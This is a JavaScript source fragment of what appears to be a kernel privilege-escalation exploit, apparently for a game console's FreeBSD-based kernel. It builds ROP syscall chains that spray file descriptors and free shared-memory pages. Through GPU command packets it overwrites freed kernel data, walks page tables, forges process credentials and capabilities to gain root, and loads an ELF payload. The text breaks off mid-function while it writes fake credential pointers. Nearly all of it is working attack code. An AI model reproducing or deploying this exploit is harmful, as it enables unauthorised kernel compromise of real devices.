q.origFoHigh = -1; q.foLow0 = -1; q.foHigh0 = -1; q.fchownChmodRet = -1; q.foLow1 = -1; q.foHigh1 = -1; q.fchmodGlobalRet = -1; q.scr0 = -1; q.chmodOk = false; q.restLo = -1; q.restHi = -1; q.newFilePtr = 0n; q.openNewRet = -1; q.closeQRet = -1; q.newFpOk = false; q.actCred = 0n; q.actLo = -1; q.actHi = -1; q.actOk = false; q.rdUid0 = -1; q.rdRuid0 = -1; q.setUidRet = -1; q.rdUid1 = -1; q.rdRuid1 = -1; q.uidA = -1; q.euidA = -1; q.restoreUidRet = -1; q.rdUid2 = -1; q.uidB = -1; q.euidB = -1; q.credEditOk = false; q.auth0 = 0n; q.auth1 = 0n; q.auth2 = 0n; q.auth3 = 0n; q.auth4 = 0n; q.caps0 = 0n; q.caps3 = 0n; q.caps4 = 0n; q.appBefore = -1; q.appAfter07 = -1; q.appRcmgr = -1; q.appRestored = -1; q.setAuth07Ret = -1; q.setAuthRcmgrRet = -1; q.setCapsRet = -1; q.restoreAuthRet = -1; q.restoreCapsRet = -1; q.credForgeOk = false; q.mntPath = 0; q.fstypePath = 0; q.fstypeKey = 0; q.fspathKey = 0; q.iov = 0; q.mp4Path = 0; q.devstatPath = 0; q.dmemcntPath = 0; q.decidPath = 0; q.mp4decidPath = 0; q.nmountRet = -1; q.dmemcntA = -1; q.mkdirRet = -1; q.mountRet = -1; q.mp4A = -1; q.mp4B = -1; q.devstatA = -1; q.devstatB = -1; q.decidC = -1; q.mp4decidC = -1; q.mountErrno = -1;
  q.closeEnabled = false; q.cleanupCur = 0; q.cleanupEnd = -1;
  q.cleanupStartUsed = 0; q.cleanupN = 0;
  q.cleanupInitQueued = false; q.cleanupInitDone = false; q.finalEmitted = false;
  q.targets = []; q.kfakeVals = []; q.injN = 0; q.injOk = 0; q.injLastErr = 0;
  q.probeR = 16; q.credR = 17; q.rootR = 18; q.staticR = 19; q.postStart = 20;
  q.injStart = 16; q.growStart = 0; q.growAdded = 0; q.scan2R = 0; q.tailChunks = 24; q.basePath = 0; q.note = '';
  q.tails = []; q.tailIdx = 0; q.fbCount = 0; q.didGrowRetry = false; q.p24FromC2 = false;
  q.restoreIdx = 0; q.restoreAllOk = true; q.restoreKind = 'R'; q.restoreDid = false; q.restoreLast = null; q.restoreBatchStart = 0; q.restoreBatchN = 0;
  q.vPost = []; q.vMatch = false; q.vWrOk = false;
  q.pid = 0; q.phase = 'init'; q.lastPhase = ''; q.slotOffs = []; q.dbgS = 0n;
  q.dmapBase = 0n; q.pidHash = 0n; q.pidMask = 0n; q.dmap1 = 0; q.dmap2 = 0;
  q.bucketAddr = 0n; q.curProc = 0n; q.procTries = 0; q.vmspace = 0n; q.pmap = 0n; q.pml4 = 0n;
  q.pml4e = 0n; q.pdpte = 0n; q.pde = 0n; q.pte = 0n; q.physByte = 0n; q.dmapAlias = 0n;
  q.idx = { pml4: 0, pdpt: 0, pd: 0, pt: 0 };
  q.walkStep = 'idle'; q.dynAddr = 0n; q.pageOk = false; q.aliasOk = false;
  q.flagsPre = []; q.flagsNew = []; q.flagsPost = []; q.writeRet = []; q.verifyOk = false; q.dbgRootFinal = false;
  q.lastPostRaw = [];
  q.walkLabel = ''; q.walkVA = 0n; q.pteSAddr = 0n; q.pteSVal = 0n; q.pteSLevel = 0;
  q.aliasLeafVal = 0n; q.aliasLeafAddr = 0n; q.aliasLeafLevel = 0; q.aliasLeafPhys = 0n;
  q.ptePageLeafVal = 0n; q.ptePageLeafAddr = 0n; q.ptePageLevel = 0; q.ptePagePhys = 0n;
  q.probeFdRet = []; q.testVA = 0n; q.testAlias = 0n; q.testLeafVal = 0n; q.testLeafAddr = 0n; q.testLevel = 0; q.testRead = -1; q.testOk = false;
  q.copyPTEAddr = 0n; q.copyLeafVal = 0n; q.copyPhys = 0n; q.copyOk = false; q.pageCopyOk = false;
  q.newPteTest = 0n; q.newPteS = 0n; q.newPteGpu = 0n; q.gpuMapRet = -1; q.gpuDirectOk = false; q.thrashTries = 0; q.remapRet = []; q.copyPTEValRead = 0n;
  q.vstep = ''; q.vmid = 0; q.vmidRec = 0n; q.vmidRoot = 0n; q.vmidLeafAddr = 0n; q.vmidLeafVal = 0n; q.vmidNewLeaf = 0n; q.vmidPatchRet = -1; q.vmRootEnt = 0n; q.vmPdpEnt = 0n; q.vmPdEnt = 0n;
  q.jitDone = false; q.liveCred = 0n; q.liveCredLo = -1; q.liveCredHi = -1; q.liveCredOk = false;
  q.jitC1Lo = -1; q.jitC1Hi = -1; q.jitA80 = -1; q.jitA84 = -1; q.jitA88 = -1; q.jitA82raw = -1; q.jitReadOk = false;
  q.jitC1LoBack = -1; q.jitC1HiBack = -1; q.jitA82Back = -1; q.jitW1 = -1; q.jitW2 = -1; q.jitBitsOk = false;
  q.jxStep = 'idle'; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = -1; q.jxRwAddr = -1; q.jxEax = -2; q.jxOk = false; q.jxWrote = false; q.jxCopied = false;
  q.jxMem = 0n; q.jxMemOk = false; q.jxRet = 0n; q.jxRetOk = false; q.jxPidOk = false; q.jxFunc = 0; q.notifyPtr = 0; q.notifyPrep = false; q.jxNotifyOk = false;
  q.ctxPtr = 0; q.ctxPrep = false; q.jxEntry = 0; q.jxSumOk = false;
  q.elfOk = false; q.elfMagic = 0; q.elfEntry = 0; q.elfPhnum = 0; q.elfPfilesz = 0; q.elfLoads = 0; q.elfRela = 0; q.elfSym = 0; q.elfUnresolved = 0; q.elfOther = 0; q.jxRelocOk = false; q.jxErrnoOk = false; q.elfType = 0;
  q.jxImg = null; q.jxOff = 0; q.jxTrunc = -1; q.jxChunksOk = 0; q.elfSrc = ''; q.elfLen = 0; q.elfErr = '';
  q.rbExp0 = 0n; q.rbExp1 = 0n; q.rbExp2 = 0n; q.rbExp3 = 0n; q.jxImageOk = false;
  q.entryArg = 0; q.entryOut = -999; q.jxEntryCalled = false; q.jxEntryOk = false;
  q.stubAddr = 0; q.stubEax = -2; q.stubRet = 0n; q.stubOk = false; q.rxWr = -999;
  q.dlRet = 0; q.dlRaw = 0n; q.dlOut = 0n; q.dlOk = false; q.bssEndOk = false;
  q.kpStep = ''; q.kpVerRet = -999; q.kpVerPtr = 0n; q.kpVerRaw = []; q.kpMaster = -1; q.kpVictim = -1; q.kpPipe0 = -1; q.kpPipe1 = -1; q.kpSrc = null; q.kpRd = [0n,0n,0n,0n]; q.kpWr = []; q.kpPFd = 0n; q.kpFdFiles = 0n; q.kpFdeM = 0n; q.kpFdeV = 0n; q.kpFileM = 0n; q.kpFileV = 0n; q.kpPcbM = 0n; q.kpPcbV = 0n; q.kpInpM = 0n; q.kpInpV = 0n; q.kpFdeP = 0n; q.kpCntM8 = 0n; q.kpCntV8 = 0n; q.kpFileP = 0n; q.kpTcOld8 = 0n; q.kpPipeFile = 0n; q.kpKdata = 0n;
  q.resOk = false; q.resMode = ''; q.resErr = ''; q.resCount = 0; q.resKBase = 0; q.resCBase = 0; q.resAligned = false; q.resNotifyMatch = false; q.resStrerrorMatch = false;
  q.jxMallocOk = false; q.jxStrlenOk = false;
  p756 = q;
  globalThis.PROBE_OUTPUTS = [];
  p756Sync('P756#', `rounds=${P756_ROUNDS}|pages=${P756_PAGES}|dups=${P756_TOTAL_DUPS}|pre=${P756_PRE_TOTAL}|post=${P756_POST_TOTAL}|fakeOff=0x${P756_FAKE_OFF.toString(16)}|expReorder=${P756_EXP.reorderR9 ? 1 : 0}|expFree=${P756_EXP.freeP2First ? 'p2first' : 'pfirst'}|expDrain=${P756_EXP.drainBytes}|expDrainW=${Object.values(P756_EXP.drainWrites || {}).reduce((a, b) => a + b, 0)}|expSplit=${P756_EXP.splitFree ? 1 : 0}|expSkipGrow=${P756_EXP.skipNoTailGrow ? 1 : 0}|expMaxTail=${P756_EXP.maxTailTries}|expRetryB=${P756_EXP.retryBOnTailFail ? 1 : 0}|probe=576|lateSplit=${P756_EXP.splitFree ? 1 : 0}|writev=1|earlyCleanup=1`);
}

function p756S(rax, args, tag) { return { rax, address: native_context.targets.syscall_wrapper, args, tag }; }
function p756E(tag) { return { address: native_context.targets.errno_fn, args: [], tag: tag || 'errno' }; }
function p756ReadErrno(v, q) {
  try {
    const epBig = v[q.ridx['errno']];
    if (epBig === undefined || epBig === null) return -1;
    const ep = Number(epBig & 0xffffffffn) + Number((epBig >> 32n) & 0xffffffffn) * 4294967296;
    const eb = read_memory(ep, 4, 'P756ERR');
    return p756U32(eb, 0);
  } catch (e) { return -1; }
}
function p756FgetflExpected(flags) {
  const f = flags >>> 0;
  return (((f - 1) >>> 0) + ((f >>> 18) & 1)) >>> 0;
}

function p756PushSrc(q, calls, ptr, tag) {
  calls.push(p756S(478, [q.xferFd, 0, 0], tag + 'Seek'));
  calls.push(p756S(4, [q.xferFd, ptr, P756_SZ], tag + 'W'));
  calls.push(p756S(478, [q.xferFd, 0, 0], tag + 'Seek2'));
  calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], tag + 'R'));
}

function p756PushPm4(q, calls, buf, tag) {
  const total = P756_PAGES * 0x1c;
  let idx = 0;
  for (let off = 0; off < total; off += P756_SOCK_CHUNK, idx++) {
    const len = Math.min(P756_SOCK_CHUNK, total - off);
    calls.push(p756S(4, [q.sv0, buf + off, len], tag + 'w' + idx));
    calls.push(p756S(3, [q.sv1, P756_CMD + off, len], tag + 'r' + idx));
  }
}
function p756SyncCalls(t, calls, q) { }

function p756StartWalk(q, label, va) {
  q.walkLabel = label; q.walkVA = va;
  const S = va;
  q.idx = { pml4: Number((S >> 39n) & 0x1ffn), pdpt: Number((S >> 30n) & 0x1ffn), pd: Number((S >> 21n) & 0x1ffn), pt: Number((S >> 12n) & 0x1ffn) };
  q.walkStep = 'pml4e';
  q.dynAddr = BigInt.asUintN(64, q.pml4 + BigInt(q.idx.pml4 * 8));
}
function p756JitEligible(q) {
  return (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone);
}
function p756RecordLeaf(q, entry, level, addr, phys) {
  if (q.walkLabel === 'S') {
    q.pteSVal = entry; q.pteSAddr = addr; q.pteSLevel = level; q.physByte = phys;
    q.dmapAlias = BigInt.asUintN(64, q.dmapBase + phys); q.pageOk = true;
    q.walkStep = 'alias_check'; q.dynAddr = q.dmapAlias;
    return;
  }
  if (q.walkLabel === 'alias') {
    q.aliasLeafVal = entry; q.aliasLeafAddr = addr; q.aliasLeafLevel = level; q.aliasLeafPhys = phys;
    p756StartWalk(q, 'ptePage', q.pteSAddr);
    return;
  }
  if (q.walkLabel === 'ptePage') {
    q.ptePageLeafVal = entry; q.ptePageLeafAddr = addr; q.ptePageLevel = level; q.ptePagePhys = phys;
    p756StartWalk(q, 'testVA', q.testVA);
    return;
  }
  if (q.walkLabel === 'testVA') {
    q.testLeafVal = entry; q.testLeafAddr = addr; q.testLevel = level;
    q.testAlias = BigInt.asUintN(64, q.dmapBase + phys);
    q.copyPTEAddr = BigInt.asUintN(64, addr + 0x88n);
    q.dynAddr = q.copyPTEAddr;
    q.walkStep = 'copypte';
    q.phase = 'read_copypte';
    return;
  }
}

function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const q = p756;
  if (R === 0) {
    const drainActive = Object.values(P756_EXP.drainWrites || {}).reduce((a, b) => a + b, 0) > 0;
    const plan = [
      p756S(5, [q.gcPath, 2], 'open_gc'),
      p756S(482, [1, P756_SHMT | P756_SHMBIG, 0x180], 'shm'),
      p756S(482, [1, P756_SHMT, 0x180], 'xfer'),
      p756S(482, [1, P756_SHMT | P756_SHMBIG, 0x180], 'shm2'),
    ];
    if (drainActive) {
      plan.push(p756S(482, [1, P756_SHMT | P756_SHMBIG, 0x180], 'drain_shm'));
      plan.push(p756S(482, [1, P756_SHMT | P756_SHMBIG, 0x180], 'drain_shm2'));
    }
    plan.push(
      p756S(135, [1, 1, 0, q.sv], 'socketpair'),
      p756S(5, [q.zeroPath, 0], 'open_zero'),
      p756S(97, [17, 3, 0], 'rtm_socket'),
      p756E(),
    );
    q.ridx = {}; plan.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return plan;
  }
  if (R === 1) {
    if (q.stop) return [p756E()];
    const calls = [];
    const drainWsum = Object.values(P756_EXP.drainWrites || {}).reduce((a, b) => a + b, 0);
    const drainSize = P756_EXP.drainChunk * drainWsum;
    if (q.drainFd >= 0 && drainSize > 0) calls.push(p756S(480, [q.drainFd, drainSize], 'truncDrain'));
    calls.push(p756S(105, [q.rtmFd, 0xffff, 0x20, q.opt, 16], 'rtm_sockopt'));
    calls.push(p756S(4, [q.rtmFd, q.msg, 0x1f0], 'rtm_write'));
    calls.push(p756S(240, [q.ts, 0], 'rtm_sleep'));
    calls.push(p756S(29, [q.rtmFd, q.reply, 0x400, 0x80, 0, 0], 'rtm_recv'));
    calls.push(p756S(6, [q.rtmFd], 'rtm_close'));
    calls.push(p756S(480, [q.shmFd, P756_VPLEN], 'truncV'));
    calls.push(p756S(121, [q.shmFd, q.patIov, P756_PAGES], 'wAll'));
    calls.push(p756S(480, [q.xferFd, P756_SZ], 'truncXfer'));
    calls.push(p756S(4, [q.xferFd, q.pat, P756_SZ], 'writeXfer'));
    calls.push(p756S(478, [q.xferFd, 0, 0], 'seekXfer0'));
    calls.push(p756S(480, [q.shm2Fd, P756_VPLEN], 'truncShm2'));
    calls.push(p756S(477, [P756_P, P756_VPLEN, P756_PROT_R | P756_PROT_GPU_R, P756_MAP_PRIVATE | P756_MAP_FIXED, q.shmFd, 0], 'mmapP'));
    calls.push(p756S(477, [P756_DST, P756_DST_LEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'mmapDST'));
    calls.push(p756S(477, [P756_CMD, P756_CMD_LEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'mmapCMD'));
    calls.push(p756S(477, [P756_SRC, P756_SRC_LEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'mmapSRC'));
    calls.push(p756S(3, [q.zeroFd, P756_DST, P756_DST_LEN], 'zeroDST'));
    calls.push(p756S(3, [q.zeroFd, P756_CMD, P756_CMD_LEN], 'zeroCMD'));
    calls.push(p756S(3, [q.zeroFd, P756_SRC, P756_SZ], 'zeroSRC'));
    calls.push(p756S(3, [q.zeroFd, P756_COPY, 0x1000], 'zeroCPY'));
    calls.push(p756S(203, [P756_P, P756_VPLEN], 'mlockP'));
    calls.push(p756S(41, [q.zeroFd], 'dupFirst'));
    calls.push({ raw: p756DupRaw(t, q.zeroFd, 150), tag: 'd1' });
    p756PushPm4(q, calls, q.pm4, 'cmdR2');
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'submitR2'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepR2'));
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 2) {
    if (q.stop) return [p756E()];
    const calls = [];
    calls.push(p756S(121, [q.shm2Fd, q.patIov, P756_PAGES], 'wAll2'));
    calls.push(p756S(477, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_GPU_R, P756_MAP_PRIVATE | P756_MAP_FIXED, q.shm2Fd, 0], 'mmapP2'));
    calls.push(p756S(203, [P756_P2, P756_VPLEN], 'mlockP2'));
    calls.push({ raw: p756DupRaw(t, q.zeroFd, 240), tag: 'd2' });
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 3 && R <= 7) {
    if (q.stop) return [p756E()];
    const calls = [];
    const raw = p756DupRaw(t, q.zeroFd, P756_DUP_R37);
    if (P756_PAGES > P756_BASE_PAGES) {
      const extra = P756_PAT_COUNTS[R - 3];
      for (let i = 0; i < extra; i++) {
        raw.push(t.pop_rax, 4, t.pop_rdi, q.shmFd, t.pop_rsi, q.pat, t.pop_rdx, P756_SZ, t.syscall_wrapper);
      }
      for (let i = 0; i < extra; i++) {
        raw.push(t.pop_rax, 4, t.pop_rdi, q.shm2Fd, t.pop_rsi, q.pat, t.pop_rdx, P756_SZ, t.syscall_wrapper);
      }
    }
    calls.push({ raw, tag: 'd' + R });
    const dw = (P756_EXP.drainWrites && P756_EXP.drainWrites[R]) || 0;
    if (q.drainFd >= 0 && dw > 0) {
      const dlen = P756_EXP.drainChunk;
      if (R === P756_EXP.drainMapR) {
        calls.push(p756S(477, [P756_BIG_VA, dlen, P756_PROT_R | P756_PROT_W, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'drMap'));
        calls.push(p756S(3, [q.zeroFd, P756_BIG_VA, dlen], 'drTouch'));
      }
      for (let i = 0; i < dw; i++) calls.push(p756S(4, [q.drainFd, P756_BIG_VA, dlen], 'drW' + R + '_' + i));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 8) {
    if (q.stop) return [p756E()];
    const calls = [];
    const needPre = P756_PRE_TOTAL - (1 + 150 + 240 + P756_DUP_R37 * 5) - 1;
    calls.push({ raw: p756DupRaw(t, q.zeroFd, needPre), tag: 'dPre' });
    calls.push(p756S(41, [q.zeroFd], 'dupPreEnd'));
    const dw8 = (P756_EXP.drainWrites && P756_EXP.drainWrites[8]) || 0;
    if (q.drainFd >= 0 && dw8 > 0) {
      const dlen = P756_EXP.drainChunk;
      if (P756_EXP.drainMapR === 8) {
        calls.push(p756S(477, [P756_BIG_VA, dlen, P756_PROT_R | P756_PROT_W, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'drMap'));
        calls.push(p756S(3, [q.zeroFd, P756_BIG_VA, dlen], 'drTouch'));
      }
      for (let i = 0; i < dw8; i++) calls.push(p756S(4, [q.drainFd, P756_BIG_VA, dlen], 'drW8_' + i));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 9) {
    if (q.stop) return [p756E()];
    const calls = [];
    // Realign the 4096 boundary from the measured pre-free fd instead of assuming
    // firstDup=14: the last pre-free fd must be 4095 so d9b's first dup (4096)
    // allocates cap8192 only after the donor free. Equals 82 at preEndFd=4013.
    const preEnd = q.preEndFd;
    const d9aCount = (preEnd > 3985 && preEnd < 4095) ? (4095 - preEnd) : 82;
    q.d9aCount = d9aCount;
    q.expectedDups = P756_PRE_TOTAL + d9aCount + P756_R9_D9B + P756_R10_DUP + 4 * 680 + 98 + 41 + 1;
    calls.push({ raw: p756DupRaw(t, q.zeroFd, d9aCount), tag: 'd9a' });
    const dw9 = (P756_EXP.drainWrites && P756_EXP.drainWrites[9]) || 0;
    if (q.drainFd >= 0 && dw9 > 0) {
      const dlen = P756_EXP.drainChunk;
      for (let i = 0; i < dw9; i++) calls.push(p756S(4, [q.drainFd, P756_BIG_VA, dlen], 'drW9_' + i));
    }
    if (P756_EXP.reorderR9) {
      calls.push(p756S(74, [P756_P, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R], 'mprotectCOW'));
      calls.push(p756S(74, [P756_P, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'mprotectGPUW'));
      if (!P756_EXP.splitFree) {
        calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R], 'mprotectCOW2'));
        calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'mprotectGPUW2'));
      }
      if (P756_EXP.freeP2First) {
        if (!P756_EXP.splitFree) calls.push(p756S(480, [q.shm2Fd, 0], 'trunc2'));
        calls.push(p756S(480, [q.shmFd, 0], 'trunc0'));
      } else {
        calls.push(p756S(480, [q.shmFd, 0], 'trunc0'));
        if (!P756_EXP.splitFree) calls.push(p756S(480, [q.shm2Fd, 0], 'trunc2'));
      }
    } else {
      calls.push(p756S(74, [P756_P, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R], 'mprotectCOW'));
      calls.push(p756S(74, [P756_P, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'mprotectGPUW'));
      calls.push(p756S(480, [q.shmFd, 0], 'trunc0'));
      if (!P756_EXP.splitFree) {
        calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R], 'mprotectCOW2'));
        calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'mprotectGPUW2'));
        calls.push(p756S(480, [q.shm2Fd, 0], 'trunc2'));
      }
    }
    calls.push({ raw: p756DupRaw(t, q.zeroFd, P756_R9_D9B), tag: 'd9b' });
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 10 && R <= 14) {
    if (q.stop) return [p756E()];
    const calls = [];
    calls.push({ raw: p756DupRaw(t, q.zeroFd, R === 10 ? P756_R10_DUP : 680), tag: 'd' + R });
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 15) {
    if (q.stop) return [p756E()];
    const calls = [];
    calls.push({ raw: p756DupRaw(t, q.zeroFd, 98), tag: 'd15a' });
    // True late split-free: prepare COW/GPUW for P2 only now and free it
    // immediately before the cap8192->cap16384 growth so the active cap16k
    // table is allocated from the second donor.
    if (P756_EXP.splitFree) {
      calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R], 'mprotectCOW2R15'));
      calls.push(p756S(74, [P756_P2, P756_VPLEN, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'mprotectGPUW2R15'));
      calls.push(p756S(480, [q.shm2Fd, 0], 'trunc2R15'));
    }
    calls.push({ raw: p756DupRaw(t, q.zeroFd, 41), tag: 'd15b' });
    calls.push(p756S(41, [q.zeroFd], 'dupEnd'));
    p756PushPm4(q, calls, q.pm4, 'cmdR3');
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'submitR3'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepR3'));
    p756PushPm4(q, calls, q.pm4P2, 'cmdR3b');
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'submitR3b'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepR3b'));
    if (q.drainFd >= 0) { calls.push(p756S(6, [q.drainFd], 'closeDrain')); q.drainFd = -1; }
    if (q.drain2Fd >= 0) { calls.push(p756S(6, [q.drain2Fd], 'closeDrain2')); q.drain2Fd = -1; }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (q.growStart > 0 && R >= q.growStart && R < q.growStart + P756_GROW_ROUNDS) {
    if (q.stop) return [p756E()];
    const idx = R - q.growStart;
    const count = idx < 12 ? 680 : 30;
    const calls = [];
    calls.push({ raw: p756DupRaw(t, q.zeroFd, count), tag: 'grow' + R });
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (q.scan2R > 0 && R === q.scan2R) {
    if (q.stop) return [p756E()];
    const calls = [];
    p756PushPm4(q, calls, q.pm4, 'cmdR3');
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'submitR3'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepR3'));
    p756PushPm4(q, calls, q.pm4P2, 'cmdR3b');
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'submitR3b'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepR3b'));
    if (q.drainFd >= 0) { calls.push(p756S(6, [q.drainFd], 'closeDrain')); q.drainFd = -1; }
    if (q.drain2Fd >= 0) { calls.push(p756S(6, [q.drain2Fd], 'closeDrain2')); q.drain2Fd = -1; }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= q.injStart && R < q.injStart + q.injN) {
    if (q.stop || !q.exploitReady) return [p756E()];
    const tgt = q.targets[R - q.injStart];
    const calls = [];
    let orig;
    try {
      orig = read_buffer(P756_DST + (tgt.region === 'c2' ? 0 : P756_VPLEN) + tgt.pg * P756_SZ, P756_SZ);
    } catch (e) { orig = new Uint8Array(P756_SZ); }
    const pb = new Uint8Array(P756_SZ); pb.set(orig, 0);
    const nfit = Math.min(q.kfakeVals.length, Math.max(0, Math.floor((P756_SZ - tgt.s) / 0x30)));
    for (let i = 0; i < nfit; i++) p756PutU64(pb, tgt.s + i * 0x30, q.kfakeVals[i]);
    write_buffer(q.pat, pb);
    const dstBase = (tgt.region === 'c2' ? P756_P2 : P756_P) + tgt.pg * P756_SZ;
    p756BuildWritePm4(q.pm4WB, P756_SRC, dstBase);
    if (R === q.injStart) {
      calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA'));
      calls.push(p756S(4, [q.xferFd, q.srcBuf, P756_SZ], 'wA'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA2'));
      calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], 'rA'));
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'writeCmdWA'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'readCmdWA'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'submitWA'));
      calls.push(p756S(240, [q.sleep50, 0], 'sleepWA'));
    }
    p756PushSrc(q, calls, q.pat, 'inj');
    calls.push(p756S(4, [q.sv0, q.pm4WB, 0x1c], 'injCmdW'));
    calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'injCmdR'));
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'injSubmit'));
    calls.push(p756S(240, [q.sleep50, 0], 'injSleep'));
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === q.probeR) {
    if (q.stop || !q.exploitReady) return [p756E()];
    const calls = [];
    calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA'));
    calls.push(p756S(4, [q.xferFd, q.srcBuf, P756_SZ], 'wA'));
    calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA2'));
    calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], 'rA'));
    calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'writeCmdWA'));
    calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'readCmdWA'));
    calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'submitWA'));
    calls.push(p756S(240, [q.sleep50, 0], 'sleepWA'));
    if (P756_EXP.debugFakeReadback) {
      calls.push(p756S(4, [q.sv0, q.pm4R, 0x1c], 'dbgCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'dbgCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'dbgSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'dbgSleep'));
    }
    for (let i = 0; i < q.candFds.length; i++) {
      calls.push(p756S(92, [q.candFds[i], 3, 0], 'gf' + i));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === q.credR) {
    if (q.stop || !q.exploitReady) return [p756E()];
    const calls = [];
    if (q.hitFd >= 0 && q.hitFd + 21 <= q.lastDup && q.readSafe && q.twentyTwo) {
      calls.push(p756S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'credLo'));
      calls.push(p756S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'credHi'));
      calls.push(p756S(92, [q.hitFd, 3, 0], 'getflAfter'));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === q.rootR) {
    if (q.stop || !q.exploitReady) return [p756E()];
    const calls = [];
    if (q.credOk && q.hitFd >= 0 && q.hitFd + 21 <= q.lastDup && q.twentyTwo) {
      const cur = read_buffer(q.srcBuf, P756_SZ);
      const np = new Uint8Array(P756_SZ); np.set(cur, 0);
      const cred = q.cred;
      p756PutU64(np, P756_FAKE_OFF + 0x00, BigInt.asUintN(64, cred - 0x8n));
      p756PutU64(np, P756_FAKE_OFF2 + 0x00, BigInt.asUintN(64, (cred + 4n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF3 + 0x00, BigInt.asUintN(64, (cred + 8n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF4 + 0x00, BigInt.asUintN(64, (cred + 0xcn) - 0xbcn));
